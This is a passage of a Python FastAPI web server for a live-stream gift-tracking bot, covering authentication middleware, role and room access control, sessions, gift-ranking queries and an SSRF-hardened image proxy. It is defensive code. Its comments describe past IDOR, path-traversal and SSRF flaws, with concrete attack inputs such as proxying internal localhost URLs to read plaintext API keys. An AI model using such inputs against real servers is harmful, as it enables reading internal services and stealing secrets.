    if now - _zombie_restarts.get(room_id, 0.0) < _CRASH_COOLDOWN:
        return
    _zombie_restarts[room_id] = now
    logger.warning("supervisor: room %s %s — 尝试重启", room_id, reason)
    await _recover_room(room_id, reason, now)


async def _supervise_loop() -> None:
    """后台巡检：进程崩溃/假死时自动重启（Windows 上「机器人意外关闭」的兜底）。"""
    if os.environ.get("AYABOT_NO_AUTOSTART") == "1":
        # 自检/预览不该跑守护：它会不断把「期望运行但没跑」的房间重新拉起来，
        # 也可能按崩溃策略去动别的进程正在管的房间。与 _auto_start_rooms 同闸。
        logger.info("room supervisor: 跳过（AYABOT_NO_AUTOSTART=1）")
        return
    await asyncio.sleep(_SUPERVISE_INTERVAL)
    logger.info("room supervisor started (interval=%ss)", int(_SUPERVISE_INTERVAL))
    while True:
        try:
            await _supervise_once()
            purged = _purge_stale_state()
            if any(purged.values()):
                logger.debug("purged stale webui state: %s", purged)
        except Exception as exc:  # noqa: BLE001
            logger.error("supervisor error: %s", exc, exc_info=True)
        await asyncio.sleep(_SUPERVISE_INTERVAL)


# ══════════════════════════════════════════════════════════════════
#  Auth middleware
# ══════════════════════════════════════════════════════════════════

def _get_current_role(request: Request) -> tuple[str, str, list]:
    """返回 (username, role, allowed_rooms) 或 ("", "", [])"""
    token = request.cookies.get("session", "")
    return _user_role(token)


async def _serve_with_cookie_slide(request: Request, call_next):
    """放行请求，并在需要时重发 session Cookie（滑动过期）。

    **必须用在每一个「已鉴权」的出口上**。中间件里管理员有一个提前
    `return await call_next(request)`，只在最后一个 return 上做续发的话，
    管理员（也就是几乎所有用户）永远拿不到新 Cookie ——
    服务端滑动了、浏览器到点照样删，用户照样被踢。
    """
    response = await call_next(request)
    token = request.cookies.get("session")
    if token and token in _SESSIONS:
        if time.time() - _SESSION_COOKIE_AT.get(token, 0.0) > _COOKIE_REFRESH_EVERY:
            _SESSION_COOKIE_AT[token] = time.time()
            response.set_cookie(
                key="session", value=token,
                max_age=_SESSION_TIMEOUT,
                httponly=True, samesite="lax",
            )
    return response


@app.middleware("http")
async def _auth_middleware(request: Request, call_next):
    """鉴权总闸。**早返回之后必须把没读的请求体丢掉**，否则客户端拿到的是连接被重置。

    uvicorn 在响应写完后会关连接；此时如果请求体还有一大截没被读（客户端还在发），
    关闭就会变成 RST。实测（真 uvicorn，200KB body，无会话）：

        无会话 POST /api/rooms  →  12 次里 10 次抛 `ConnectionResetError [WinError 10054]`
        GET /api/me             →  12 次全部正常 401

    浏览器 fetch 拿到 RST 只会报「网络错误」/「Failed to fetch」——
    用户看到的是「保存失败」「启动失败」，而不是「请重新登录」，
    于是根本不知道要重新登录。这也是全量门禁里 `check_all_routes` 偶发
    FLAKY 的真正原因（它把 code=0 当 5xx 记）。

    修法不动那些 return 点（有 10 多处，漏一个就复发），在**一个地方**兜：
    响应已经生成但还没发出时，把剩余的请求体读完丢掉。
    """
    response = await _auth_gate(request, call_next)
    if request.method not in ("GET", "HEAD", "OPTIONS"):
        # 和上面的 413 判定用同一个上限：XML 导入允许 64MB，别把它当成「读不完」。
        _cap = (_MAX_XML_BYTES if _XML_IMPORT_PATH_RE.match(request.url.path)
                else _MAX_REQUEST_BYTES)
        try:
            _cl = int(request.headers.get("content-length") or 0)
        except ValueError:
            _cl = 0
        # 超过上限的请求**不读**：413 已经发出去了，再等它传完 8MB 只是拖慢拒绝。
        # 这种情况下客户端拿到什么取决于它自己（浏览器会显示上传失败），
        # 而不是「点了没反应」——本来就是被拒的请求。
        if _cl <= _cap:
            await _drain_request_body(request, limit=_cap)
    return response


#: 丢弃残留请求体的最长等待。**必须有上限**：客户端声称 content-length=900000
#: 却只发 1000 字节就挂住时（断线、代理截断、恶意慢速上传），无上限的 drain
#: 会把连接一直挂在中间件里。实测不加超时后这种半截请求会一直等下去。
_DRAIN_TIMEOUT = 2.0


async def _drain_request_body(request: Request, limit: int | None = None) -> bool:
    """把没被消费的请求体读完丢掉（不累积，只计数）。返回是否读干净。

    `limit` 默认取全局请求体上限 —— 超过上限的请求在中间件里已经被 413 拒了，
    这时候再读完整 8MB 没有意义（而且客户端本来就在被拒的路径上）。
    """
    cap = _MAX_REQUEST_BYTES if limit is None else limit

    async def _drain() -> bool:
        read = 0
        async for chunk in request.stream():
            read += len(chunk)
            if read > cap:
                return False
        return True

    try:
        return await asyncio.wait_for(_drain(), timeout=_DRAIN_TIMEOUT)
    except asyncio.TimeoutError:
        # 客户端没发完就不发了：让它自己超时断开，别把连接挂在中间件里
        return False
    except RuntimeError:
        # `Stream consumed`：下游已经读过（或按块消费过）了，没有残留
        return True
    except Exception:  # noqa: BLE001
        # 客户端已断开 / 读超时：没什么可丢的了
        return False


async def _auth_gate(request: Request, call_next):
    client_ip = request.client.host if request.client else "unknown"

    # Allow login page, auth endpoint, image proxy, and static icons without auth
    path = request.url.path
    # 注意：`/api/proxy_image` **不在这里**。它是带 url 参数的代理接口，
    # 免登录等于给全世界的开放代理（还能 SSRF 打内网），必须要求登录。
    if path == "/api/login":
        # 登录是唯一免鉴权的写接口，必须在这里自己限速（下面那句
        # `_rate_limited` 在它之后，管不到它）。
        if _login_limited(client_ip):
            return JSONResponse({"error": "尝试过于频繁，请稍后再试"}, status_code=429)
        return await call_next(request)

    # 登录页（`tab === 'help'`）里有的是**打赏二维码**，未登录时也要能显示。
    # 以前这两个不在白名单里，`<img src="/figs/alipay.jpg">` 会拿到一个
    # 302 + `<script>window.location.href="/"</script>` —— 图片标签拿到的是
    # HTML，浏览器显示裂图，用户以为「没打包进去 / 文件丢了」。
    # 它们是不带任何用户数据的两张静态图，公开无风险。
    _PUBLIC_STATIC = ("/", "/favicon.ico", "/icon-192.png",
                      "/figs/alipay.jpg", "/figs/wechat.png")
    if path in _PUBLIC_STATIC or path.startswith("/vendor/"):
        return await call_next(request)

    # 全局请求体上限：真正需要大 body 的只有弹幕 XML 导入
    # （它自己另有 64MB 校验 `danmaku_xml.MAX_XML_BYTES`，必须放行），
    # 其余接口给 8MB 足够；不设上限时一个未登录的大 POST 就能把内存吃满。
    try:
        _cl = int(request.headers.get("content-length") or 0)
    except ValueError:
        _cl = 0
    _body_cap = (_MAX_XML_BYTES if _XML_IMPORT_PATH_RE.match(path)
                 else _MAX_REQUEST_BYTES)
    if _cl > _body_cap:
        return JSONResponse(
            {"error": f"请求体太大（上限 {_body_cap // 1048576} MB）"},
            status_code=413)

    # 外部查询接口：**只**放行「自身带 token 校验的只读查询」。
    # 以前这里是 `path.startswith("/api/external/")` —— 整个前缀免登录，
    # 于是 `POST /api/external/api_token`（重置密钥，响应里带明文新密钥）、
    # `clear_key`、`api_domain`、`restart` 全部**不需要任何凭证**，
    # 任何一个能碰到 WebUI 端口的设备都能改掉别人的外部 API 配置。
    if request.method == "GET" and path in _PUBLIC_EXTERNAL_GETS:
        return await call_next(request)

    if path == "/api/proxy_image":
        # 图片单独一个宽松的桶：一屏排行榜 50 个头像不该把「保存」按钮饿死。
        _limited = _image_rate_limited(client_ip)
    else:
        _limited = _rate_limited(client_ip)
    if _limited:
        # 以前是 `{"error":"rate limited"}` —— 英文、没说多久、也没说怎么办，
        # 前端把它原样拼进「加载失败: ...」，用户完全不知道是「太快了」。
        return JSONResponse(
            {"error": "操作过于频繁，请稍等几秒再试（每个 IP 每分钟最多 60 次接口请求）",
             "hint": "rate_limited"},
            status_code=429,
            headers={"Retry-After": "10"},
        )

    # API paths need auth
    if not _check_auth(request):
        if path.startswith("/api/"):
            return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)
        return FastResponse(
            content='<script>window.location.href="/"</script>',
            status_code=302,
        )

    # ── 路径标识符校验（对所有角色生效，必须在 admin 短路之前）──
    # 房间号/uid 会被拼进文件路径，`..` + 反斜杠可以跳出 rooms/ 和 accounts/。
    _m_room = _ROOM_PATH_RE.match(path)
    if _m_room and not _valid_ident(_m_room.group(1)):
        logger.warning("拒绝非法房间号: %r (%s %s)", _m_room.group(1), request.method, path)
        return JSONResponse({"error": "房间号不合法"}, status_code=400)
    _m_acc = _ACCOUNT_PATH_RE.match(path)
    if _m_acc and not _valid_ident(_m_acc.group(1)):
        logger.warning("拒绝非法账号 uid: %r (%s %s)", _m_acc.group(1), request.method, path)
        return JSONResponse({"error": "uid 不合法"}, status_code=400)

    # ── Role-based access control ──
    _, role, _ = _get_current_role(request)
    method = request.method

    # Admin can do everything
    if role == "admin":
        return await _serve_with_cookie_slide(request, call_next)

    # 非管理员一律按最小权限处理。
    #
    # 以前这里写的是 `if role == "user":`，而 WebUI 的「新增主播账号」表单
    # 写入的 role 是 **"streamer"**（见 saveStreamer 的 body.role）。
    # 于是每个由界面创建的主播账号都既不等于 admin、也不等于 user，
    # 直接落到最后 `return await call_next(request)` —— 上一轮加的
    # 房间 ACL / 写操作白名单对它们**完全不生效**，等于全权限。
    # 现在改成「只有 admin 是特权角色」，未知角色也一律收紧。
    if role != "admin":
        username_early, _, _ = _get_current_role(request)
        # Blocked paths for regular users
        if path.startswith("/api/admin/"):
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)
        if path == "/api/general_config" and method == "POST":
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)
        if path == "/api/llm_config" and method == "POST":
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)
        if path in ("/api/users", "/api/users/update", "/api/users/admin_password") or \
           path.startswith("/api/users/"):
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)
        # 新建房间是管理员操作
        if path.rstrip("/") == "/api/rooms" and method == "POST":
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

        # 全局密钥类接口：这些响应里带**明文** LLM api_key
        # （/api/general_config 的 llm.api_key、/api/llm_config 的 api_key、
        #   /api/llm_config/export 整份导出、/api/templates 里保存的模板）
        # 普通账号只需要管自己的房间，不该看到管理员的密钥。
        if path in _SECRET_PATHS or path.startswith(_ADMIN_ONLY_PREFIXES):
            logger.warning("ACL deny: user=%s 读取全局密钥接口 %s", username_early, path)
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

        # ── 房间级 ACL + 写操作默认拒绝 ──
        # 以前这里**完全没校验 allowed_rooms**：`/api/rooms/{id}/*` 的 24 个接口
        # （含删除房间、删历史数据、清弹幕、重写配置、重置 API 密钥）任何登录用户
        # 都能对**任意房间**调用，只要知道房间号。allowed_rooms 只用来过滤房间列表，
        # 属于形同虚设的权限模型（典型 IDOR）。
        username, _, allowed = _get_current_role(request)
        allowed_set = set(allowed or [])
        m = _ROOM_PATH_RE.match(path)
        suffix = (m.group(2) or "").rstrip("/") if m else ""

        # 1) 房间归属：只要路径里带 room_id，就必须在自己名下
        if m and m.group(1) not in allowed_set:
            logger.warning(
                "ACL deny: user=%s room=%s path=%s (allowed=%s)",
                username, m.group(1), path, allowed,
            )
            return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

        # 1b) **查询参数里的 room_id 也要过同一道闸**。
        # 路径 ACL 只看得见 `/api/rooms/{id}/...`，而有些端点把房间号放在
        # `?room_id=` 上（`/api/danmaku_log`、`/api/external/*`）。实测：
        # `allowed_rooms=[A]` 的主播账号访问 `/api/danmaku_log?room_id=B`
        # 直接拿到 B 房间的弹幕 —— 房间 ACL 对这条路完全不生效（IDOR）。
        qs_room = request.query_params.get("room_id", "")
        if qs_room:
            if not _valid_ident(qs_room):
                logger.warning("ACL deny: 查询参数 room_id 非法 %r (%s %s)",
                               qs_room, method, path)
                return JSONResponse({"error": "房间号不合法"}, status_code=400)
            if qs_room not in allowed_set:
                logger.warning(
                    "ACL deny: user=%s 查询参数 room=%s path=%s (allowed=%s)",
                    username, qs_room, path, allowed,
                )
                return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

        # 2) 写操作默认拒绝，只放行明确白名单
        if method in ("POST", "PUT", "PATCH", "DELETE"):
            permitted = (suffix in _USER_ROOM_MUTATIONS) if m \
                else (path.rstrip("/") in _USER_GLOBAL_MUTATIONS)
            if not permitted:
                logger.warning(
                    "ACL deny: user=%s 无权执行 %s %s（普通账号只允许启停/改自己房间与改密码）",
                    username, method, path,
                )
                return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    return await _serve_with_cookie_slide(request, call_next)


# ══════════════════════════════════════════════════════════════════
#  Auth API
# ══════════════════════════════════════════════════════════════════

@app.post("/api/login")
async def api_login(request: Request):
    client_ip = request.client.host if request.client else "unknown"

    # 登录是最容易被拿来做两件事的接口：爆破密码、塞超大 body 吃内存。
    try:
        cl = int(request.headers.get("content-length") or 0)
    except ValueError:
        cl = 0
    if cl > _LOGIN_MAX_BODY:
        return JSONResponse({"error": "登录请求太大了"}, status_code=413)

    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    username = str(body.get("username", "") or "")
    password = str(body.get("password", "") or "")

    # 用户名维度限速（IP 维度在中间件里已经查过）
    if _login_limited(client_ip, username):
        return JSONResponse(
            {"error": "登录失败次数过多，请 5 分钟后再试"}, status_code=429)

    # 检查多用户配置（使用密码哈希比对）
    users = _load_users()
    user_info = users.get(username)
    must_reset = False
    if user_info:
        stored_hash = user_info.get("password_hash", "")
        # compare_digest：普通 == 会在第一个不同字节就返回，理论上可测时序
        if stored_hash and secrets.compare_digest(stored_hash, _hash_password(password)):
            role = user_info.get("role", "user")
            allowed_rooms = user_info.get("allowed_rooms", [])
            must_reset = user_info.get("must_reset_password", False)
        else:
            _login_record_fail(client_ip, username)
            return JSONResponse({"error": "用户名或密码不对", "hint": "bad_credentials"}, status_code=403)
    # 空密码一律不许登录：配置里 `web_ui.password: ""`（用户手改配置、
    # 或者从别处拷来一份没填密码的 config.yaml）时，`password == AUTH_PASS`
    # 会退化成 `"" == ""` —— 知道用户名就能进管理员。和外部 API 的
    # 「空 token 通过」是同一类错误：**空 secret 必须当成「没配置」，不是「匹配」**。
    elif (AUTH_USER and AUTH_PASS
          and username == AUTH_USER and password == AUTH_PASS):
        # 兼容旧配置（config.yaml 中的账号密码）
        role = "admin"
        allowed_rooms = []
    else:
        _login_record_fail(client_ip, username)
        return JSONResponse({"error": "用户名或密码不对", "hint": "bad_credentials"}, status_code=403)

    _login_clear(client_ip, username)

    token = secrets.token_hex(32)
    _SESSIONS[token] = (time.time() + _SESSION_TIMEOUT, username, role, allowed_rooms)

    # 不再在响应体里回传 token：cookie 是 httponly 的，回传一份到 JS
    # 等于撤销了 httponly 的保护（任何 XSS 都能把它读走）。
    resp = JSONResponse({"ok": True, "role": role, "username": username,
                         "must_reset_password": must_reset})
    resp.set_cookie(
        key="session", value=token,
        max_age=_SESSION_TIMEOUT,
        httponly=True, samesite="lax",
    )
    return resp


@app.get("/api/me")
async def api_me(request: Request):
    """当前登录会话的信息（刷新页面后靠它恢复登录态）。

    为什么需要它：session cookie 是 **httponly** 的，JS 用 `document.cookie`
    根本看不到它。而前端原来是用 `document.cookie.includes('session=')` 猜
    「是否已登录」—— 这个猜法永远为 false。于是**每按一次 F5 都要求重新登录**，
    哪怕服务端的会话还完全有效（实测：刷新后 /api/rooms 仍返回 200，
    界面却停在登录框）。同样的原因让「退出登录」也从来没生效过。

    返回 401 表示没有有效会话，前端据此显示登录框。
    """
    token = request.cookies.get("session", "")
    username, role, allowed = _user_role(token)
    if not username:
        return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)
    must_reset = False
    try:
        users = _load_users()
        info = users.get(username) or {}
        must_reset = bool(info.get("must_reset_password"))
    except Exception:  # noqa: BLE001
        pass
    return {
        "ok": True,
        "username": username,
        "role": role,
        "allowed_rooms": allowed or [],
        "must_reset_password": must_reset,
    }


@app.post("/api/logout")
async def api_logout(request: Request):
    """注销当前会话：**服务端真的把 token 删掉**，不只是前端把界面收起来。

    以前前端 `doLogout` 只做 `document.cookie = 'session=;max-age=0'`，
    而 cookie 是 httponly 的 —— 这行代码改不动它。结果「退出登录」只是把
    UI 藏起来，会话在服务端一直有效到过期，同一台机器上再打开页面又是登录状态。
    """
    token = request.cookies.get("session", "")
    if token:
        _SESSIONS.pop(token, None)
        _SESSION_COOKIE_AT.pop(token, None)
    resp = JSONResponse({"ok": True})
    resp.delete_cookie("session")
    return resp


# ══════════════════════════════════════════════════════════════════
#  Data API
# ══════════════════════════════════════════════════════════════════

@app.get("/api/ranking")
async def api_ranking(start: str, end: str, gift_type: str = "all"):
    """api_ranking —— 薄包装，真正的活在线程里跑。"""
    return await asyncio.to_thread(
        _api_ranking_blocking,
        start,
        end,
        gift_type,
    )


def _api_ranking_blocking(start: str, end: str, gift_type: str = "all"):
    """
    gift_type: all / gift / blindbox
    """
    # **连接必须显式 close**：Windows 上一个没关的 sqlite 连接会让库文件
    # 在**循环 GC 之前**一直不可删除/替换（实测最小复现：函数内 connect 不 close，
    # 返回后 os.replace 立刻 WinError 32；gc.collect() 之后才恢复）。
    # 而 `_get_db()` 在多房间部署（根库不存在）时会退回到**第一个房间**的 bot.db
    # —— 也就是点一下这几个遗留接口，那个房间就删不掉了。
    conn: Optional[sqlite3.Connection] = None
    try:
        s_start, _ = _parse_date(start)
        _, e_end = _parse_date(end)

        where_clause = "ts >= ? AND ts < ?"
        params: list[Any] = [s_start, e_end]

        # 连击汇总（老库里的 COMBO_SEND）是前面若干条 SEND_GIFT 的合计副本：
        # 算进来会把条数/价值/盈亏全部翻倍（它的 gift_num 可能是 0 也可能是合计）。
        where_clause += " AND event_type = 'SEND_GIFT'"

        if gift_type == "blindbox":
            where_clause += " AND is_blind_box = 1"
        elif gift_type == "gift":
            where_clause += " AND is_blind_box = 0"

        conn = _get_db()
        rows = conn.execute(
            f"""
            SELECT uid, uname,
                   -- 普通礼物的价值不在 actual_value 里（那一列只对盲盒有意义，
                   -- 普通礼物恒为 0）；它在 raw_json.total_coin（金瓜子）。
                   -- 以前这里直接 SUM(actual_value)，于是除盲盒外的礼物价值全是 0，
                   -- 用户看到「排行里金额都是 0」。单位：电池（金瓜子 ÷100）。
                   CAST(SUM(CASE WHEN is_blind_box = 1 THEN actual_value
                                 ELSE CAST(CASE WHEN json_valid(raw_json)
                                                THEN json_extract(raw_json, '$.total_coin')
                                                ELSE 0 END AS INTEGER) / 100
                            END) AS REAL) AS total_val,
                   CAST(SUM(profit_value)  AS REAL) AS total_profit,
                   CAST(SUM(CASE WHEN is_blind_box=1 THEN gift_num ELSE 0 END) AS INTEGER) AS blindbox_count,
                   CAST(SUM(CASE WHEN is_blind_box=0 THEN gift_num ELSE 0 END) AS INTEGER) AS gift_count
            FROM gift_events
            WHERE {where_clause}
            GROUP BY uid
            -- 并列必须有确定性顺序（见 _room_ranking_blocking 里的说明）
            ORDER BY total_val DESC, gift_count DESC, uid ASC
            LIMIT 20
            """,
            params,
        ).fetchall()
        return [dict(r) for r in rows]
    except ValueError as exc:
        # 日期格式错是用户输入问题，不该报 500
        return JSONResponse({"error": f"日期格式不对：{exc}"}, status_code=400)
    except FileNotFoundError as exc:
        # 多房间模式下没有全局库：给可读的 404，而不是 "no such table" 500
        return JSONResponse({"error": str(exc)}, status_code=404)
    except Exception as exc:
        logger.exception("ranking api failed")
        return _error_response(exc)
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass

@app.get("/api/user_gifts")
async def api_user_gifts(uid: int, date: str, gift_type: str = "all"):
    """遗留接口：薄包装，真正的活在线程里跑（`_ensure_gift_cache` 先在外面等）。"""
    await _ensure_gift_cache()
    return await asyncio.to_thread(_api_user_gifts_blocking, uid, date, gift_type)


def _api_user_gifts_blocking(uid: int, date: str, gift_type: str = "all"):
    # 连接必须显式 close（见 `_api_ranking_blocking` 里的说明）
    conn: Optional[sqlite3.Connection] = None
    try:
        # `_ensure_gift_cache()` 已经在包装层 await 过了：这里是**同步**函数，
        # 里面不能有 await（否则就是一个 `def` 里写 await 的语法错误，
        # 或者被当成协程对象永远不执行）。
        day_start, day_end = _parse_date(date)

        where_clause = "uid = ? AND ts >= ? AND ts < ?"
        params: list[Any] = [uid, day_start, day_end]

        if gift_type == "blindbox":
            where_clause += " AND is_blind_box = 1"
        elif gift_type == "gift":
            where_clause += " AND is_blind_box = 0"

        conn = _get_db()
        rows = conn.execute(
            f"SELECT * FROM gift_events WHERE {where_clause} ORDER BY ts ASC",
            params,
        ).fetchall()

        results = []
        last_guard: dict[int, int] = {}  # uid -> 从 SEND_GIFT 记住的 guard_level
        for r in rows:
            item = dict(r)
            raw = json.loads(item.pop("raw_json", "{}")) if isinstance(item.get("raw_json"), str) else {}

            # COMBO_SEND 是连击总结包，其数量是前面SEND_GIFT的总和
            # 过滤掉避免重复计数，SEND_GIFT已完整记录了每次送礼
            if item.get("event_type", "") == "COMBO_SEND":
                # 但它的 guard_level 可以拿来给后续事件兜底（实际上相同UID的后继事件可能有完整数据）
                # 从 sender_uinfo 提取头像兜底
                if not raw.get("face"):
                    raw["face"] = raw.get("sender_uinfo", {}).get("base", {}).get("face", "")
                continue

            # 头像
            face = raw.get("face") or raw.get("data", {}).get("face") or ""
            item["avatar"] = face

            # 大航海等级
            guard = _safe_int(raw.get("guard_level") or raw.get("data", {}).get("guard_level", 0))
            if guard:
                last_guard[item["uid"]] = guard
            item["guard_level"] = guard

            gift_id = _safe_int(raw.get("giftId") or raw.get("gift_id") or 0)
            gift_name = raw.get("giftName") or raw.get("gift_name") or item.get("gift_name", "")
            item["gift_name"] = gift_name

            # 图标：按 id 查，查不到按名字查；COMBO_SEND 额外查 gift_info
            icon = ""
            if gift_id and gift_id in _GIFT_ICON_CACHE:
                icon = _GIFT_ICON_CACHE[gift_id]
            elif gift_name and gift_name in _GIFT_NAME_CACHE:
                icon = _GIFT_NAME_CACHE[gift_name]
            if not icon:
                icon = raw.get("gift_info", {}).get("img_basic", "")
            item["gift_icon"] = icon

            item["price"] = _safe_int(raw.get("price") or raw.get("total_coin") or 0)

            results.append(item)

        # 合并：相同礼物、相同 guard_level、2分钟内 → 合并数量
        merged: list[dict[str, Any]] = []
        for item in results:
            if merged:
                last = merged[-1]
                same_gift = last["gift_name"] == item["gift_name"]
                same_guard = last["guard_level"] == item["guard_level"]
                time_diff = abs(item["ts"] - last["ts"]) < 120
                if same_gift and same_guard and time_diff:
                    last["gift_num"] += item["gift_num"]
                    last["ts"] = max(last["ts"], item["ts"])
                    continue
            merged.append(item)
        return merged
    except FileNotFoundError as exc:
        return JSONResponse({"error": str(exc)}, status_code=404)
    except Exception as exc:
        logger.exception("user_gifts api failed")
        return _error_response(exc)
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass


@app.get("/api/user_dates")
async def api_user_dates(uid: int):
    """api_user_dates —— 薄包装，真正的活在线程里跑。"""
    return await asyncio.to_thread(
        _api_user_dates_blocking,
        uid,
    )


def _api_user_dates_blocking(uid: int):
    """获取某用户有送礼记录的所有日期（去重后的 YYYY-MM-DD 列表）."""
    # 连接必须显式 close（见 `_api_ranking_blocking` 里的说明）
    conn: Optional[sqlite3.Connection] = None
    try:
        conn = _get_db()
        rows = conn.execute(
            """
            SELECT DISTINCT ayabot_date(ts) AS d
            FROM gift_events
            -- 只认 SEND_GIFT：老库里的 COMBO_SEND 是连击汇总的**重复副本**
            -- （和排行/导出/`#盲盒统计` 同一个口径）。不过滤的话，日历上会
            -- 出现「点进去只有 0 元连击行」的日期。
            WHERE uid = ? AND event_type = 'SEND_GIFT'
            ORDER BY d DESC
            LIMIT 60
            """,
            (uid,),
        ).fetchall()
        return [r["d"] for r in rows if r["d"]]
    except FileNotFoundError as exc:
        return JSONResponse({"error": str(exc)}, status_code=404)
    except Exception as exc:
        logger.exception("user_dates api failed")
        return _error_response(exc)
    finally:
        if conn is not None:
            try:
                conn.close()
            except Exception:  # noqa: BLE001
                pass


@app.get("/api/time")
async def api_time():
    """返回配置时区的当前时间信息。

    前端不能拿 `new Date().toISOString().slice(0,10)` 当「今天」——那取的是 **UTC** 日期，
    东八区凌晨 0 点到 8 点之间会拿到昨天，导出/查询的默认日期直接错一天。
    """
    return {
        "tz": tzutil.tz_name(),
        "today": tzutil.today_str(),
        "month": tzutil.month_str(),
        "now_ts": int(time.time()),
    }


@app.post("/api/delete_old")
async def api_delete_old(request: Request):
    """删除指定日期之前的数据."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    date_str = body.get("date", "")
    try:
        # 按配置时区解释这个日期，和统计/导出用同一口径
        before_ts = tzutil.range_before(date_str)
        cut_month = tzutil.month_str(before_ts)
    except ValueError:
        return JSONResponse({"error": "日期格式不对，应为 YYYY-MM-DD"}, status_code=400)

    try:
        # 删一整段历史 + 重算聚合是秒级的（大库更久），必须放线程里。
        info = await asyncio.to_thread(_delete_old_legacy_blocking, before_ts, cut_month)
        return info
    except FileNotFoundError as exc:
        return JSONResponse({"error": str(exc)}, status_code=404)
    except Exception as exc:  # noqa: BLE001
        logger.exception("delete failed")
        return _error_response(exc)


def _delete_old_legacy_blocking(before_ts: int, cut_month: str) -> dict:
    """遗留接口 `/api/delete_old` 的同步实现（调用方必须 to_thread）。

    **和房间版 `_delete_old_blocking` 对齐**：
      - 删除前必须备份（以前这里没有 —— 而它是不可恢复的）；
      - `guard_events` 要一起删（否则大航海页还留着几年的记录，看起来像没删干净）。
    响应从 `{"deleted_events": n}` 扩成带明细的 dict，老字段名保留。
    """
    from app.storage import StatsStore  # noqa: PLC0415

    # 破坏性操作：禁止退化到「随便一个房间库」，否则会删错人的数据
    conn = _get_db(allow_room_fallback=False)
    db_path = Path(_DB_PATH)

    backup_path = ""
    try:
        st = StatsStore(str(db_path))
        try:
            got = st.backup_before_destructive("delete_old_legacy")
        finally:
            st._conn.close()
        if got:
            backup_path = str(got)
    except Exception as exc:  # noqa: BLE001
        logger.warning("遗留 delete_old 前备份失败（继续执行）：%s", exc)

    try:
        affected = [r[0] for r in conn.execute(
            "SELECT DISTINCT month FROM gift_events WHERE ts < ?", (before_ts,)).fetchall()]
        deleted = conn.execute("DELETE FROM gift_events WHERE ts < ?", (before_ts,)).rowcount
        deleted_guards = 0
        has_guard = conn.execute(
            "SELECT 1 FROM sqlite_master WHERE type='table' AND name='guard_events'"
        ).fetchone()
        if has_guard:
            deleted_guards = conn.execute(
                "DELETE FROM guard_events WHERE ts < ?", (before_ts,)).rowcount
        conn.execute("DELETE FROM monthly_blindbox_stats WHERE month < ?", (cut_month,))
        conn.execute("DELETE FROM monthly_gift_stats WHERE month < ?", (cut_month,))
        conn.commit()
    finally:
        # 失败路径也要关连接（Windows 上泄漏的 sqlite 句柄会锁住库文件）
        try:
            conn.close()
        except Exception:  # noqa: BLE001
            pass
    # 边界月份只删了一部分，聚合要按明细重算，否则会偏大
    if affected:
        store = StatsStore(str(db_path))
        try:
            store.rebuild_monthly_stats(affected)
        finally:
            store._conn.close()
    out: dict = {"deleted_events": deleted, "deleted_guards": deleted_guards}
    if backup_path:
        out["backup_path"] = backup_path
    return out


# ══════════════════════════════════════════════════════════════════
#  Image proxy
# ══════════════════════════════════════════════════════════════════

def _check_proxy_image_url(url: str) -> str:
    """校验 `/api/proxy_image` 的目标 URL，返回错误原因（空串表示通过）。

    以前这里**完全不校验**：`url` 想填什么就填什么，而接口又是免登录的。
    实测 `/api/proxy_image?url=http://127.0.0.1:8799/internal` 会把本机
    任意 HTTP 服务的响应原样返回（内网探测 + 读内网服务），同时它还能被当作
    公开图片代理去刷服务器带宽。现在只放行 http(s) + B站图片 CDN 域名。
    """
    try:
        parsed = urllib.parse.urlsplit(url)
    except Exception:
        return "invalid url"
    if parsed.scheme not in ("http", "https"):
        return "scheme not allowed"
    host = (parsed.hostname or "").lower()
    if not host:
        return "missing host"
    # 禁止直连 IP / localhost（哪怕后面的后缀规则被绕过）
    try:
        ipaddress.ip_address(host)
        return "ip literal not allowed"
    except ValueError:
        pass
    if host in ("localhost", "localhost.localdomain") or host.endswith(".localhost"):
        return "localhost not allowed"
    if not any(host == suf.lstrip(".") or host.endswith(suf) for suf in _ALLOWED_IMAGE_SUFFIXES):
        return f"host not allowed: {host}"
    return ""


class _ImageFetchError(Exception):
    """取图失败（带状态码，429 需要外层重试）。"""

    def __init__(self, status: int, msg: str) -> None:
        super().__init__(msg)
        self.status = status


async def _fetch_image_checked(session, url: str) -> tuple[bytes, str]:
    """GET 一个图片 URL，**逐跳校验重定向**，返回 (body, content_type)。

    为什么必须自己跟重定向：aiohttp 的 GET 默认 `allow_redirects=True`，
    而白名单只校验**最初的** URL。白名单域名上的一个开放重定向
    （或 CDN 的 3xx）就能把请求带到 `http://127.0.0.1:<port>/api/general_config`，
    内网响应被原样返回给调用方 —— 完整的 SSRF 绕过，而且这个接口对
    所有已登录用户开放。

    最多 `_MAX_IMAGE_REDIRECTS` 跳，每一跳都跑 `_check_proxy_image_url`。
    """
    cur = url
    for _hop in range(_MAX_IMAGE_REDIRECTS + 1):
        async with session.get(
            cur,
            timeout=aiohttp.ClientTimeout(total=10),
            headers={"User-Agent": "Mozilla/5.0 Ayabot Proxy"},
            allow_redirects=False,
        ) as resp:
            if resp.status in (301, 302, 303, 307, 308):
                loc = resp.headers.get("Location") or ""
                if not loc:
                    raise _ImageFetchError(resp.status, f"HTTP {resp.status} 没有 Location")
                nxt = urllib.parse.urljoin(cur, loc)
                why = _check_proxy_image_url(nxt)
                if why:
                    logger.warning("proxy_image redirect blocked (%s): %s",
                                   why, redact_url(nxt, limit=200))
                    raise _ImageFetchError(resp.status, f"重定向被拒绝：{why}")
                cur = nxt
                continue
            if resp.status != 200:
